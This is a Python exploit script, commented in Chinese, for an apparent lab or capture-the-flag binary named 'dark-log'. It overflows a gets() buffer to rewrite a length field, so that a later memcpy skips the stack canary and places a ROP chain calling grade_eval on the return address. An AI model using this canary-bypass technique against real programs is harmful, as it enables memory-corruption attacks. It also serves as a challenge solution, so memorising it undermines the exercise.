#!/usr/bin/env python3
"""

思路
----
dark-log 用 -fstack-protector 编译，input() 的栈帧如下（相对 input 的 rbp）：

    rbp-0x120  expression[128]   <- gets()（无长度检查！）
    rbp-0x0a0  logMsg[128]
    rbp-0x020  int len
    rbp-0x01c  pad[8]（外加编译器填充）
    rbp-0x008  canary             <- 我们猜不出它的值
    rbp+0x000  saved rbp
    rbp+0x008  返回地址

如果直接用 gets() 一路写到返回地址， canary会出现问题，
函数末尾的校验失败就会走 __stack_chk_fail 把进程杀掉。

但这个函数自己给了我们第二次写的机会：

    memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression));

f.len 就是同一个结构体里紧跟在 expression 后面的字段，
所以溢出 expression 就能把 len 改成任意值。取

    len = 0xa8   ==>   dest = (rbp - 0xa0) + 0xa8 = rbp + 8

这样那 128 字节的 memcpy 正好从返回地址处开始写，
即「跳过」了 canary，把 ROP 链直接写到返回地址所在的位置；
canary 全程没有被碰过（gets() 补的那个 '\0' 落在它最低字节上，
而该字节按设计本来就是 0x00）。

被复制的 128 字节内容是：

    [rbp+0x08] 0x4018a3   pop rdi ; ret   （从 "41 5f c3" 中间错位切出）
    [rbp+0x10] 4          rdi = 4
    [rbp+0x18] 0x401677   grade_eval
    [rbp+0x20] 0x4017f5   main
"""
import struct
import sys

POP_RDI_RET = 0x4018A3
GRADE_EVAL = 0x401677
MAIN = 0x4017F5

LEN = 0xA8                    # dest = logMsg + len = rbp + 8，正好是返回地址

chain = struct.pack("<Q", POP_RDI_RET)
chain += struct.pack("<Q", 4)
chain += struct.pack("<Q", GRADE_EVAL)
chain += struct.pack("<Q", MAIN)
chain = chain.ljust(128, b"\x00")     # 补齐到 sizeof(expression) = 128

payload = chain                        # [0x000,0x080) expression
payload += b"B" * 128                  # [0x080,0x100) logMsg（会被 gets 覆盖，无所谓）
payload += struct.pack("<I", LEN)      # [0x100,0x104) f.len = 0xa8
payload += b"C" * 20                   # [0x104,0x118) 编译器填充 + pad[8]
# 总长 280 字节：gets() 补的 '\0' 落在 canary 最低字节上，
# 而该字节按设计就是 0x00，所以 canary 的值保持不变。
payload += b"\n"

assert len(payload) == 281, len(payload)
sys.stdout.buffer.write(payload)
